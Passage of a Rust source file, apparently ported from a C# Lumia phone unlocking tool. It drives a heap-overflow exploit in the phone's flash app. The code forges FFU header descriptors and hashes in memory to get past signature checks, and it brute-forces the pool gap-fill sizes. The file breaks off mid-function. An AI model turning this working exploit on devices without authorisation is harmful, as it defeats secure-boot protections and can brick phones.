//! The older method (`LumiaV2CustomFlashInternal` in
//! `LumiaV2UnlockBootViewModel.cs`): the signed headers of a real FFU of the
//! phone, then an exploit header that overflows a pool allocation of the
//! flash app and rewrites those headers in its memory.
//!
//! # How the C# drives it
//!
//! The parts below map one to one onto the C#; the caller does the talking
//! and the waiting.
//!
//! 1. Before anything here: `ReadPhoneInfo`, a switch to the phone info app
//!    and back (`SwitchToPhoneInfoAppContext`, `ReadPhoneInfo` of the phone
//!    info app for the product type, `SwitchToFlashAppContext`; the legacy
//!    variants when the app version is below 2), the choice of the
//!    reference FFU and of the emergency programmer. Then
//!    [`check_reference`], [`crate::payload::validate_parts`] with the chunk
//!    size of the reference FFU, [`check_phone`]: in this order.
//! 2. `GetGptChunkFromFlashOrBootMgr(chunk size)`: the chunk with the
//!    partition table that every attempt writes back first.
//! 3. With `DoResetFirst`: `ResetPhone`, wait up to 40 s for the phone to
//!    come back (load the emergency programmer and reset through Firehose if
//!    it comes back in emergency download mode, then wait again; ask for a
//!    manual reset when nothing comes), then `ResetPhoneToFlashMode` if it
//!    is in the boot manager. It must end in flash mode.
//! 4. The payloads ([`crate::payload::payloads_for`] with the chunk size of
//!    the reference FFU) and the flashing profile from the settings: a
//!    [`ProfileSearch`].
//! 5. For every attempt, [`ProfileSearch::begin_attempt`] gives the settings:
//!    - `SetTransferTimeout(input, output)` with
//!      [`AttemptSettings::input_timeout_ms`] and `output_timeout_ms`.
//!    - With [`AttemptSettings::allocate_async_buffers`]: wait
//!      [`AttemptSettings::delay_before_start_async`], `StartAsyncFlash`, wait
//!      [`AttemptSettings::delay_before_end_async`], `EndAsyncFlash`.
//!    - With [`AttemptSettings::allocate_backup_buffers`]:
//!      `BackupPartitionToRam` for each of [`BACKUP_PARTITIONS`].
//!    - When one of these fails the attempt is over (init failed); the C#
//!      still runs the memory model, but sends nothing more.
//!    - [`ExploitAttempt::new`], then [`ExploitAttempt::phase`] until a
//!      phase ends with [`PhaseEnd::Finished`]. Each [`Step`] of a phase is
//!      one call (see [`Command`]). [`Step::FlashStarted`] follows the send
//!      of the partition table chunk: from then on the flash is in progress,
//!      and the C# sets the transfer time limit back to 30 s for both
//!      directions.
//!    - On success the C# saves the profile ([`AttemptSettings`] has the four
//!      values) and reports it.
//!    - A failure before the flash is in progress fails the attempt. After
//!      it, a failure aborts the whole custom flash, except a lost
//!      connection, which only ends the attempt (the C# then tries the next
//!      phase once, if there is one, which fails at once).
//! 6. After a failed attempt: when the attempt failed with an error, the C#
//!    sets the time limit to 3 s, resets the pipes (`ResetDevice`) and sends
//!    `ResetPhone`. After a lost connection, when the phone has not left
//!    within 500 ms it does the same. Then it waits for the phone: up to
//!    20 s while it is still there, else 40 s (emergency programmer and
//!    manual reset as in step 3). In the boot manager it calls
//!    `SwitchToFlashAppContext` and waits up to 30 s (10 s when that call
//!    lost the connection); when it is still in the boot manager it resets
//!    it (3 s limit, `ResetDevice`, `ResetPhone`), asks for a manual reset
//!    and tries `SwitchToFlashAppContext` once more with 15 s. It must end
//!    in flash mode; then `DisableRebootTimeOut`. If the phone ends in
//!    another mode the C# stops searching and fails.
//!    [`ProfileSearch::finish_attempt`] then gives the next attempt or says
//!    that the search is over.
//! 7. After the search: `SetTransferTimeout(30000)`. On success with
//!    `ClearFlashingStatusAtEnd` false: [`ExploitAttempt::hard_exit`], then
//!    `ResetPhone`, so that the phone crashes while it frees its memory and
//!    does not write its NV variables; then wait up to 40 s for it (emergency
//!    programmer as in step 3). Otherwise `ResetPhone`. Without success the
//!    custom flash fails.

use sha2::{Digest, Sha256};

use crate::command::{ChunkBuffer, Command, PayloadData};
use crate::dispatch::is_older_flash_app;
use crate::memory::{AllocationId, PAGE_SIZE, UefiMemorySim};
use crate::payload::FlashingPayload;
use crate::{Error, PhoneFlashInfo, ReferenceFfu, Result, ffu_protocol, flash_options};

/// The partitions the experimental variant has the flash app back up to
/// memory before an attempt, in this order.
pub const BACKUP_PARTITIONS: [&str; 5] = ["MODEM_FSG", "MODEM_FS1", "MODEM_FS2", "SSD", "DPP"];

/// `NokiaPhoneModel.DefaultTransferTimeoutMs`.
pub const DEFAULT_TRANSFER_TIMEOUT_MS: u32 = 30000;

/// `NokiaPhoneModel.FastProbeTimeoutMs`, used before a phone that stopped
/// answering is reset.
pub const FAST_PROBE_TIMEOUT_MS: u32 = 3000;

/// How often an attempt whose initialisation failed is repeated with the
/// same settings.
pub const MAX_INIT_RETRIES_PER_CANDIDATE: u32 = 2;

/// Size of the boot manager application in a UEFI partition: the first file
/// whose name contains `BootMgrApp`. The older method estimates the memory
/// gap the exploit has to fill from it.
pub fn boot_manager_size(uefi_partition: &[u8]) -> Result<u32> {
    let uefi = wpi_uefi::Uefi::parse(uefi_partition).map_err(|e| Error::Uefi(e.to_string()))?;
    let name = uefi
        .files()
        .iter()
        .filter_map(|file| file.name.as_deref())
        .find(|name| name.contains("BootMgrApp"))
        .ok_or(Error::NoBootManager)?
        .to_owned();
    let file = uefi
        .file(&name)
        .map_err(|e| Error::Uefi(e.to_string()))?
        .ok_or(Error::NoBootManager)?;
    Ok(file.len() as u32)
}

/// The options byte of the header commands: [`flash_options::SKIP_WRITE`]
/// with `skip_write`, [`flash_options::SKIP_SIGNATURE_CHECK`] when the boot
/// loader is not secure.
pub fn options(skip_write: bool, info: &PhoneFlashInfo) -> u8 {
    let mut options = if skip_write {
        flash_options::SKIP_WRITE
    } else {
        0
    };
    if !info.is_bootloader_secure {
        options |= flash_options::SKIP_SIGNATURE_CHECK;
    }
    options
}

/// Checks the reference FFU: a full flash needs the whole file, and only
/// full flash images (update type 0) are taken. In this order.
pub fn check_reference(ffu: &ReferenceFfu, perform_full_flash_first: bool) -> Result<()> {
    if perform_full_flash_first && ffu.is_partial {
        return Err(Error::PartialFfu);
    }
    let update_type = wpi_bytes::le::read_u32(&ffu.store_header, 0)
        .map_err(|_| Error::range("update type", 0, 4, ffu.store_header.len()))?;
    if update_type != 0 {
        return Err(Error::NotFullFlash(update_type));
    }
    Ok(())
}

/// Checks the phone: Sync V2 protocol, then flash protocol 2 or later.
pub fn check_phone(info: &PhoneFlashInfo) -> Result<()> {
    if info.secure_ffu_supported_protocol_mask & ffu_protocol::SYNC_V2 == 0 {
        return Err(Error::ProtocolSyncV2NotSupported);
    }
    if info.flash_app_protocol_version_major < 2 {
        return Err(Error::FlashProtocolTooOld(
            info.flash_app_protocol_version_major,
        ));
    }
    Ok(())
}

/// A flashing profile: the settings that worked for a phone before
/// (`FlashProfile`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct FlashProfile {
    /// `FillSize`: how much of the memory gap is filled first.
    pub fill_size: u32,
    /// `HeaderSize`: the size the exploit header allocation is announced with.
    pub header_size: u32,
    /// `AssumeImageHeaderFallsInGap`.
    pub assume_image_header_falls_in_gap: bool,
    /// `AllocateAsyncBuffersOnPhone`.
    pub allocate_async_buffers_on_phone: bool,
}

/// The bounds of the search, from the size of the boot manager.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct SearchLimits {
    /// `EstimatedGapFill`: the size of the boot manager less 0x18000,
    /// rounded down to chunks. The search starts here.
    pub estimated_gap_fill: u32,
    /// `MaximumGapFill`: twice the boot manager (four times in the
    /// experimental variant), rounded up to chunks.
    pub maximum_gap_fill: u32,
    /// `MaximumAttempts`. It is only shown to the user; the search does not
    /// stop there.
    pub maximum_attempts: i32,
}

impl SearchLimits {
    /// The limits for a reference image, computed in 32 bits as the C# does.
    pub fn new(ffu: &ReferenceFfu, experimental: bool) -> Self {
        let size = ffu.boot_manager_size;
        let estimated_gap_fill = ffu.round_down_to_chunks(size.wrapping_sub(0x18000));
        let (factor, attempts_per_chunk) = if experimental { (4, 8) } else { (2, 4) };
        let maximum_gap_fill = ffu.round_up_to_chunks(size.wrapping_mul(factor));
        let maximum_attempts =
            ((maximum_gap_fill / ffu.chunk_size + 1) as i32).wrapping_mul(attempts_per_chunk);
        Self {
            estimated_gap_fill,
            maximum_gap_fill,
            maximum_attempts,
        }
    }
}

/// The settings of one attempt.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct AttemptSettings {
    /// `AttemptCount`, from 1.
    pub attempt: u32,
    /// The attempt number the C# shows: at most `maximum_attempts`.
    pub shown_attempt: u32,
    /// `MaximumAttempts`.
    pub maximum_attempts: i32,
    /// Whether the C# shows that it is scanning for a profile (no profile
    /// was loaded, or it did not work).
    pub scanning: bool,
    /// `CurrentGapFill`.
    pub gap_fill: u32,
    /// `ExploitHeaderAllocationSize`.
    pub exploit_header_allocation_size: u32,
    /// `AssumeImageHeaderFallsInGap`: the image header is not modelled in memory.
    pub assume_image_header_falls_in_gap: bool,
    /// `AllocateAsyncBuffersOnPhone`.
    pub allocate_async_buffers: bool,
    /// `AllocateBackupBuffersOnPhone`.
    pub allocate_backup_buffers: bool,
    /// The input time limit of the attempt: 30 s for a full flash, else 10 s.
    pub input_timeout_ms: u32,
    /// The output time limit of the attempt.
    pub output_timeout_ms: u32,
    /// The wait before `StartAsyncFlash`: 250 ms, 150 ms more per retry.
    pub delay_before_start_async: std::time::Duration,
    /// The wait before `EndAsyncFlash`: 150 ms, 50 ms more per retry.
    pub delay_before_end_async: std::time::Duration,
}

/// How an attempt ended, as [`ProfileSearch::finish_attempt`] needs to know it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AttemptOutcome {
    /// Every phase went through.
    Succeeded,
    /// `StartAsyncFlash`, `EndAsyncFlash` or `BackupPartitionToRam` failed.
    InitFailed,
    /// The attempt failed before the flash was in progress, or the
    /// connection was lost.
    Failed,
    /// Something other than a lost connection failed while the flash was in
    /// progress. The C# stops searching.
    Aborted,
}

/// What comes after an attempt.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum NextStep {
    /// The custom flash went through.
    Done,
    /// Reset the phone and make another attempt with
    /// [`ProfileSearch::begin_attempt`].
    Retry,
    /// The search is over without success: the custom flash failed.
    GiveUp,
}

/// The search for settings that work (the attempt loop of the C#).
#[derive(Debug, Clone)]
pub struct ProfileSearch {
    limits: SearchLimits,
    chunk_size: u32,
    experimental: bool,
    perform_full_flash_first: bool,
    profile: Option<FlashProfile>,
    attempt: u32,
    gap_fill: u32,
    exploit_header_allocation_size: u32,
    assume_image_header_falls_in_gap: bool,
    allocate_async_buffers: bool,
    allocate_backup_buffers: bool,
    async_scan_completed: bool,
    init_retry_count: u32,
}

impl ProfileSearch {
    /// A search for a reference image, starting with `profile` if one was found.
    pub fn new(
        ffu: &ReferenceFfu,
        experimental: bool,
        perform_full_flash_first: bool,
        profile: Option<FlashProfile>,
    ) -> Self {
        let limits = SearchLimits::new(ffu, experimental);
        let mut search = Self {
            limits,
            chunk_size: ffu.chunk_size,
            experimental,
            perform_full_flash_first,
            profile,
            attempt: 0,
            gap_fill: limits.estimated_gap_fill,
            exploit_header_allocation_size: 0,
            assume_image_header_falls_in_gap: true,
            allocate_async_buffers: true,
            allocate_backup_buffers: false,
            async_scan_completed: false,
            init_retry_count: 0,
        };
        if let Some(profile) = profile {
            search.gap_fill = profile.fill_size;
            search.exploit_header_allocation_size = profile.header_size;
            search.allocate_async_buffers = profile.allocate_async_buffers_on_phone;
            search.assume_image_header_falls_in_gap = profile.assume_image_header_falls_in_gap;
        }
        search
    }

    /// The bounds of the search.
    pub fn limits(&self) -> SearchLimits {
        self.limits
    }

    /// The profile that is being tried, until it fails.
    pub fn profile(&self) -> Option<FlashProfile> {
        self.profile
    }

    /// Starts the next attempt.
    pub fn begin_attempt(&mut self) -> AttemptSettings {
        self.attempt += 1;
        let scanning = self.profile.is_none() || self.attempt > 1;
        if scanning {
            self.exploit_header_allocation_size = self.gap_fill.wrapping_add(self.chunk_size);
        }
        let retries = self.init_retry_count;
        AttemptSettings {
            attempt: self.attempt,
            shown_attempt: if (self.attempt as i64) < i64::from(self.limits.maximum_attempts) {
                self.attempt
            } else {
                self.limits.maximum_attempts as u32
            },
            maximum_attempts: self.limits.maximum_attempts,
            scanning,
            gap_fill: self.gap_fill,
            exploit_header_allocation_size: self.exploit_header_allocation_size,
            assume_image_header_falls_in_gap: self.assume_image_header_falls_in_gap,
            allocate_async_buffers: self.allocate_async_buffers,
            allocate_backup_buffers: self.allocate_backup_buffers,
            input_timeout_ms: if self.perform_full_flash_first {
                DEFAULT_TRANSFER_TIMEOUT_MS
            } else {
                10000
            },
            output_timeout_ms: DEFAULT_TRANSFER_TIMEOUT_MS,
            delay_before_start_async: std::time::Duration::from_millis(
                250 + u64::from(retries) * 150,
            ),
            delay_before_end_async: std::time::Duration::from_millis(150 + u64::from(retries) * 50),
        }
    }

    /// Ends an attempt and moves the settings on to the next candidate.
    ///
    /// The order of the candidates: a loaded profile first; when it fails,
    /// the search starts over without it. The gap fill then goes from the
    /// estimate one chunk up, one chunk down, two up, two down and so on.
    /// When the way down reaches 0 first, it goes on up one chunk at a time
    /// to the maximum; when the way up passes the maximum first, it goes on
    /// down to 0. That round is made four times: as it starts, with the
    /// image header modelled in memory, without async buffers, and without
    /// both. An attempt whose initialisation failed is repeated up to
    /// [`MAX_INIT_RETRIES_PER_CANDIDATE`] times; the experimental variant
    /// tries every candidate once more with backup buffers.
    /// [`SearchLimits::maximum_attempts`] does not end the search.
    pub fn finish_attempt(&mut self, outcome: AttemptOutcome) -> NextStep {
        match outcome {
            AttemptOutcome::Succeeded => return NextStep::Done,
            AttemptOutcome::Aborted => return NextStep::GiveUp,
            AttemptOutcome::InitFailed | AttemptOutcome::Failed => {}
        }

        let est = self.limits.estimated_gap_fill;
        let max = self.limits.maximum_gap_fill;
        let chunk = self.chunk_size;

        if self.profile.is_some() {
            self.assume_image_header_falls_in_gap = true;
            self.allocate_async_buffers = true;
            self.allocate_backup_buffers = false;
            self.async_scan_completed = false;
            self.init_retry_count = 0;
            self.gap_fill = est;
            self.profile = None;
        } else if outcome == AttemptOutcome::InitFailed
            && self.init_retry_count < MAX_INIT_RETRIES_PER_CANDIDATE
        {
            self.init_retry_count += 1;
        } else if self.experimental && !self.allocate_backup_buffers {
            self.init_retry_count = 0;
            self.allocate_backup_buffers = true;
        } else {
            self.init_retry_count = 0;
            self.allocate_backup_buffers = false;
            let old = self.gap_fill;
            if old <= est {
                self.gap_fill = est.wrapping_add(est.wrapping_sub(old)).wrapping_add(chunk);
                if self.gap_fill > max {
                    if old > 0 {
                        self.gap_fill = old.wrapping_sub(chunk);
                    } else if !self.next_round() {
                        return NextStep::GiveUp;
                    }
                }
            } else if old <= est.wrapping_mul(2) {
                self.gap_fill = est.wrapping_sub(old.wrapping_sub(est));
            } else {
                self.gap_fill = old.wrapping_add(chunk);
                if self.gap_fill > max && !self.next_round() {
                    return NextStep::GiveUp;
                }
            }
        }
        NextStep::Retry
    }

    /// Starts the gap fill over with the next variant, if there is one left.
    fn next_round(&mut self) -> bool {
        let est = self.limits.estimated_gap_fill;
        if self.assume_image_header_falls_in_gap {
            self.assume_image_header_falls_in_gap = false;
            self.gap_fill = est;
        } else if !self.async_scan_completed && self.allocate_async_buffers {
            self.async_scan_completed = true;
            self.allocate_async_buffers = false;
            self.assume_image_header_falls_in_gap = true;
            self.gap_fill = est;
        } else {
            return false;
        }
        true
    }
}

/// What the older method flashes and how.
#[derive(Debug, Clone, Copy)]
pub struct OlderInput<'a> {
    /// The reference FFU.
    pub ffu: &'a ReferenceFfu,
    /// The chunk with the partition table from `GetGptChunkFromFlashOrBootMgr`;
    /// at least one chunk long.
    pub gpt_chunk: &'a [u8],
    /// The payloads, in the order of [`crate::payload::payloads_for`].
    pub payloads: &'a [FlashingPayload],
    /// What the phone reported.
    pub info: &'a PhoneFlashInfo,
    /// `PerformFullFlashFirst`: send the whole reference FFU first.
    pub perform_full_flash_first: bool,
    /// `SkipWrite`.
    pub skip_write: bool,
    /// `ClearFlashingStatusAtEnd`. When false, the flash is never allowed to
    /// finish, and it ends with [`ExploitAttempt::hard_exit`].
    pub clear_flashing_status_at_end: bool,
    /// `ShowProgress`: send progress values, else 0.
    pub show_progress: bool,
}

/// One step of a phase.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Step {
    /// Make this call.
    Send(Command),
    /// The partition table chunk went through: the flash is in progress.
    FlashStarted,
}

/// How a phase ends once its steps went through.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PhaseEnd {
    /// Every payload is written; the attempt succeeded.
    Finished,
    /// The headers were full: call [`ExploitAttempt::phase`] for the next phase.
    MorePhases,
    /// The C# fails after these steps, with an exception that ends the
    /// attempt (or aborts the flash when it is in progress), or would loop
    /// forever.
    Fails(Error),
}

/// One phase of an attempt: as many payloads as the headers of the
/// reference FFU have room for.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Phase {
    /// `FlashingPhase`, from 0.
    pub index: u32,
    /// Index of the first payload of the phase.
    pub first_payload: u32,
    /// Number of payloads in the phase.
    pub payload_count: u32,
    /// The steps, in order.
    pub steps: Vec<Step>,
    /// What happens after them.
    pub end: PhaseEnd,
}

/// One attempt of the older method with fixed settings. It owns the memory
/// model, which carries over from one phase to the next.
#[derive(Debug, Clone)]
pub struct ExploitAttempt<'a> {
    input: OlderInput<'a>,
    settings: AttemptSettings,
    options: u8,
    sim: UefiMemorySim,
    security: AllocationId,
    image: Option<AllocationId>,
    store: AllocationId,
    partial: AllocationId,
    phase: u32,
    start_index: u32,
    flash_in_progress: bool,
    last_header_v2_size: u32,
    chunks_done: u32,
    state: AttemptState,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum AttemptState {
    Running,
    Succeeded,
    Stopped,
}

impl<'a> ExploitAttempt<'a> {
    /// Lays out the headers of the reference FFU in the memory model (the
    /// security header, the image header unless it is assumed to fall in
    /// the gap, the store header, then the exploit header allocation).
    ///
    /// In the C# this happens outside the error handling of the attempt: an
    /// error here ends the whole custom flash.
    pub fn new(input: OlderInput<'a>, settings: &AttemptSettings) -> Result<Self> {
        let ffu = input.ffu;
        let mut sim = UefiMemorySim::new();
        let security = sim.allocate_pool(ffu.security_header.len() as u32)?;
        sim.copy_to(security, 0, &ffu.security_header)?;
        let image = if settings.assume_image_header_falls_in_gap {
            None
        } else {
            let image = sim.allocate_pool(ffu.image_header.len() as u32)?;
            sim.copy_to(image, 0, &ffu.image_header)?;
            Some(image)
        };
        let store = sim.allocate_pool(ffu.store_header.len() as u32)?;
        sim.copy_to(store, 0, &ffu.store_header)?;
        let partial = sim.allocate_pool(settings.exploit_header_allocation_size)?;

        Ok(Self {
            options: options(input.skip_write, input.info),
            input,
            settings: *settings,
            sim,
            security,
            image,
            store,
            partial,
            phase: 0,
            start_index: 0,
            flash_in_progress: false,
            last_header_v2_size: 0,
            chunks_done: 0,
            state: AttemptState::Running,
        })
    }

    /// The memory model as it stands.
    pub fn memory(&self) -> &UefiMemorySim {
        &self.sim
    }

    /// The allocations of the security header, the image header (if it is
    /// modelled), the store header and the exploit header, in that order.
    pub fn allocations(
        &self,
    ) -> (
        AllocationId,
        Option<AllocationId>,
        AllocationId,
        AllocationId,
    ) {
        (self.security, self.image, self.store, self.partial)
    }

    /// Whether the partition table chunk was sent in this attempt.
    pub fn flash_in_progress(&self) -> bool {
        self.flash_in_progress
    }

    /// `DestinationChunkIndex`: how many payload steps the attempt has gone
    /// through, the partition table chunk included, as far as built.
    pub fn chunks_done(&self) -> u32 {
        self.chunks_done
    }

    /// The total size of the exploit header the last phase announced
    /// (`LastHeaderV2Size`).
    pub fn last_header_v2_size(&self) -> u32 {
        self.last_header_v2_size
    }

    /// Builds the next phase. Call it first after [`ExploitAttempt::new`],
    /// then again as long as a phase ends with [`PhaseEnd::MorePhases`] and
    /// all its steps went through.
    pub fn phase(&mut self) -> Result<Phase> {
        if self.state != AttemptState::Running {
            return Err(Error::Sequence("the attempt has no more phases"));
        }
        let first_payload = self.start_index;
        let index = self.phase;
        let mut steps = Vec::new();
        let (count, end) = match self.build_phase(&mut steps) {
            Ok((count, headers_full)) => {
                if headers_full {
                    (count, PhaseEnd::MorePhases)
                } else {
                    (count, PhaseEnd::Finished)
                }
            }
            Err(error) => (0, PhaseEnd::Fails(error)),
        };

        match &end {
            PhaseEnd::Finished => self.state = AttemptState::Succeeded,
            PhaseEnd::MorePhases => {
                self.start_index += count;
                if self.flash_in_progress {
                    self.phase += 1;
                }
            }
            PhaseEnd::Fails(_) => self.state = AttemptState::Stopped,
        }
        Ok(Phase {
            index,
            first_payload,
            payload_count: count,
            steps,
            end,
        })
    }

    fn send(steps: &mut Vec<Step>, command: Command) {
        steps.push(Step::Send(command));
    }

    fn page(&self) -> Command {
        Command::SendFfuHeaderV2 {
            total_header_length: self.settings.gap_fill,
            offset: 0,
            data: vec![0; PAGE_SIZE as usize],
            options: self.options,
        }
    }

    fn fill_gap(&self, steps: &mut Vec<Step>, again: bool) {
        if self.settings.gap_fill > PAGE_SIZE {
            if again {
                // The total size must grow past the last one so that the flash
                // app does not process the header, and the offset must be 0 to
                // reset its buffers.
                Self::send(
                    steps,
                    Command::SendFfuHeaderV2 {
                        total_header_length: self.last_header_v2_size.wrapping_add(1),
                        offset: 0,
                        data: vec![0],
                        options: self.options,
                    },
                );
            }
            Self::send(steps, self.page());
        }
    }

    fn exploit_header(&mut self, steps: &mut Vec<Step>) -> Result<()> {
        Self::send(
            steps,
            Command::SendFfuHeaderV2 {
                total_header_length: self.settings.exploit_header_allocation_size,
                offset: 0,
                data: vec![0; PAGE_SIZE as usize],
                options: self.options,
            },
        );
        let partial = *self.sim.allocation(self.partial);
        let security = *self.sim.allocation(self.security);
        let mut remaining = security
            .tail_end
            .wrapping_add(1)
            .wrapping_sub(partial.content_start)
            .wrapping_sub(PAGE_SIZE);
        let mut header_offset = PAGE_SIZE;
        let write_buffer_size = self.input.info.write_buffer_size;
        if remaining > 0 && write_buffer_size == 0 {
            return Err(Error::WriteBufferTooSmall {
                write_buffer_size,
                chunk_size: self.input.ffu.chunk_size,
            });
        }
        while remaining > 0 {
            let fill = remaining.min(write_buffer_size);
            let data = self.sim.copy_from(self.partial, header_offset, fill)?;
            let total = header_offset.wrapping_add(fill).wrapping_add(1);
            Self::send(
                steps,
                Command::SendFfuHeaderV2 {
                    total_header_length: total,
                    offset: header_offset,
                    data,
                    options: self.options,
                },
            );
            self.last_header_v2_size = total;
            remaining -= fill;
            header_offset = header_offset.wrapping_add(fill);
        }
        Ok(())
    }

    fn full_flash(&self, steps: &mut Vec<Step>) -> Result<()> {
        let ffu = self.input.ffu;
        let write_buffer_size = self.input.info.write_buffer_size;
        let mut position = ffu.header_size();
        if position < ffu.file_len && write_buffer_size == 0 {
            return Err(Error::WriteBufferTooSmall {
                write_buffer_size,
                chunk_size: ffu.chunk_size,
            });
        }
        let total = ffu.total_chunk_count as u32;
        let mut chunk_index: i32 = 0;
        while position < ffu.file_len {
            let size = (ffu.file_len - position).min(u64::from(write_buffer_size)) as u32;
            chunk_index = chunk_index.wrapping_add((size / ffu.chunk_size) as i32);
            let progress = if self.input.show_progress {
                (f64::from(chunk_index.wrapping_add(1)) * 100.0 / f64::from(total)) as i32
            } else {
                0
            };
            Self::send(
                steps,
                Command::SendFullFlashPayload {
                    file_offset: position,
                    length: size,
                    progress,
                },
            );
            position += u64::from(size);
        }
        Ok(())
    }

    /// The body of one phase; returns the payload count and `HeadersFull`.
    fn build_phase(&mut self, steps: &mut Vec<Step>) -> Result<(u32, bool)> {
        let input = self.input;
        let ffu = input.ffu;
        let chunk = ffu.chunk_size;

        self.fill_gap(steps, self.phase > 0);
        Self::send(
            steps,
            Command::SendFfuHeaderV1 {
                header: ffu.ffu_header(),
                options: self.options,
            },
        );
        let full_flash = input.perform_full_flash_first && self.phase == 0;
        if full_flash {
            self.full_flash(steps)?;
        }

        // Where the new descriptors and hashes go in the headers in memory.
        let security = u64::from(self.sim.allocation(self.security).content_start);
        let store = u64::from(self.sim.allocation(self.store).content_start);
        let mut descriptor_offset: u32 = 0xF8;
        let catalog_size = self.sim.read_u32(security + 0x18)?;
        let mut hash_offset = 0x20u32.wrapping_add(catalog_size);
        let mut descriptor_length = 0u32;
        let mut descriptor_count = 0u32;
        let mut hash_table_size;
        if full_flash {
            // After a full flash the new descriptors and hashes go after the
            // ones of the image.
            descriptor_length = self.sim.read_u32(store + 0xD4)?;
            descriptor_offset = descriptor_offset.wrapping_add(descriptor_length);
            descriptor_count = self.sim.read_u32(store + 0xD0)?;
            hash_table_size = self.sim.read_u32(security + 0x1C)?;
        } else {
            // Keep the hashes of the image and store headers.
            hash_table_size =
                ((ffu.image_header.len() + ffu.store_header.len()) / chunk as usize * 0x20) as u32;
        }
        hash_offset = hash_offset.wrapping_add(hash_table_size);

        // A negative room becomes a huge one, as in the C#.
        let hash_space = (ffu.security_header.len() as i64 - i64::from(hash_offset)) as u32;
        let descriptor_space =
            (ffu.store_header.len() as i64 - i64::from(descriptor_offset)) as u32;

        let fip = self.flash_in_progress;
        let mut security_size: u32 = if fip { 0 } else { 0x20 };
        let mut store_size: u32 = if fip { 0 } else { 0x10 };
        let mut count = 0u32;
        let mut headers_full = false;
        for payload in input.payloads.iter().skip(self.start_index as usize) {
            let new_security = security_size.wrapping_add(payload.security_header_size());
            let new_store = store_size.wrapping_add(payload.store_header_size());
            if new_security > hash_space || new_store > descriptor_space {
                headers_full = true;
                break;
            }
            count += 1;
            security_size = new_security;
            store_size = new_store;
        }

        hash_table_size = hash_table_size.wrapping_add(security_size);
        descriptor_count =
            descriptor_count
                .wrapping_add(count)
                .wrapping_add(if fip { 0 } else { 1 });
        descriptor_length = descriptor_length.wrapping_add(store_size);
        // One descriptor more than is sent keeps the flash app waiting, so
        // that it does not finish the flash (and write the flashing status)
        // before the last phase, or ever when the status must stay.
        if !input.clear_flashing_status_at_end || headers_full {
            descriptor_count = descriptor_count.wrapping_add(1);
        }

        let store_at = |offset: u32| (store + u64::from(offset)) as usize;
        let security_at = |offset: u32| security + u64::from(offset);
        self.sim.write_u32(store_at(0xD4), descriptor_length)?;
        self.sim.write_u32(store_at(0xD0), descriptor_count)?;
        self.sim
            .write_u32(security_at(0x1C) as usize, hash_table_size)?;
        // FlashOnlyTableLength 0 makes the progress bar of the phone white at once.
        self.sim.write_u32(store_at(0xEC), 0)?;
        self.sim.write_u32(store_at(0xE8), 1)?;

        if !fip {
            // The partition table chunk goes first, to chunk 0.
            for (i, value) in [1u32, 1, 0, 0].into_iter().enumerate() {
                self.sim
                    .write_u32(store_at(descriptor_offset) + 4 * i, value)?;
            }
            descriptor_offset = descriptor_offset.wrapping_add(0x10);
            let gpt = input.gpt_chunk.get(..chunk as usize).ok_or(Error::range(
                "chunk with the partition table",
                0,
                u64::from(chunk),
                input.gpt_chunk.len(),
            ))?;
            let digest = Sha256::digest(gpt);
            self.sim.write_bytes(security_at(hash_offset), &digest)?;
            hash_offset = hash_offset.wrapping_add(0x20);
        }

        for payload in input
            .payloads
            .iter()
            .skip(self.start_index as usize)
            .take(count as usize)
        {
            self.sim.write_u32(
                store_at(descriptor_offset),
                payload.target_locations.len() as u32,
            )?;
            self.sim
                .write_u32(store_at(descriptor_offset) + 4, payload.chunk_count)?;
            descriptor_offset = descriptor_offset.wrapping_add(8);
            for &location in &payload.target_locations {
                self.sim.write_u32(store_at(descriptor_offset), 0)?; // from the start of the disk
                self.sim
                    .write_u32(store_at(descriptor_offset) + 4, location)?;
                descriptor_offset = descriptor_offset.wrapping_add(8);
            }
            for hash in &payload.chunk_hashes {
                self.sim.write_bytes(security_at(hash_offset), hash)?;
                hash_offset = hash_offset.wrapping_add(0x20);
            }
        }

        self.exploit_header(steps)?;
        self.payload_steps(steps, count)?;

        // The C# would build this phase again and again.
        if headers_full && count == 0 && fip {
            return Err(Error::NoRoomForPayload(self.start_index));
        }
        Ok((count, headers_full))
    }

    /// The sends of the payloads of a phase, as the C# groups them.
    fn payload_steps(&mut self, steps: &mut Vec<Step>, count: u32) -> Result<()> {
        let input = self.input;
        let chunk = input.ffu.chunk_size;
        let chunk_len = chunk as usize;
        let older = is_older_flash_app(input.info);
        let max_payload = if older {
            chunk
        } else {
            input.info.write_buffer_size
        };
        let per_buffer = i64::from(max_payload / chunk);
        let start = i64::from(self.start_index);
        let count = i64::from(count);
        let total = input.payloads.len() as i64;

        let mut buffer = ChunkBuffer::zeroed(max_payload as usize);
        let mut send = false;
        let mut in_buffer: usize = 0;
        let first = if self.flash_in_progress { 0 } else { -1 };
        for i in first..count {
            if !self.flash_in_progress {
                let gpt = input
                    .gpt_chunk
                    .get(..chunk_len)
                    .ok_or(Error::range(
                        "chunk with the partition table",
                        0,
                        u64::from(chunk),
                        input.gpt_chunk.len(),
                    ))?
                    .to_vec();
                self.chunks_done = self.chunks_done.wrapping_add(1);
                Self::send(
                    steps,
                    Command::SendFfuPayloadV1 {
                        data: PayloadData::Bytes(gpt),
                        progress: 0,
                        chunks_done: self.chunks_done,
                    },
                );
                steps.push(Step::FlashStarted);
                self.flash_in_progress = true;
                continue;
            }

            let index = (start + i) as usize;
            let payload = &input.payloads[index];
            if in_buffer as i64 == per_buffer - 1 {
                send = true;
            }
            // The C# compares the index in all payloads with the count of
            // this phase. In later phases that is always true, so every
            // payload goes alone.
            if start + i + 1 >= count {
                send = true;
                buffer = buffer.resized((in_buffer + 1) * chunk_len, in_buffer * chunk_len);
            }
            if !send
                && start + i + 1 < count
                && input
                    .payloads
                    .get(index + 1)
                    .is_some_and(|next| next.chunk_count != 1 || next.target_locations.len() != 1)
            {
                send = true;
                buffer = buffer.resized((in_buffer + 1) * chunk_len, in_buffer * chunk_len);
            }

            if payload.chunk_count != 1 {
                buffer = ChunkBuffer::zeroed(payload.chunk_count as usize * chunk_len);
                for j in 0..payload.chunk_count as usize {
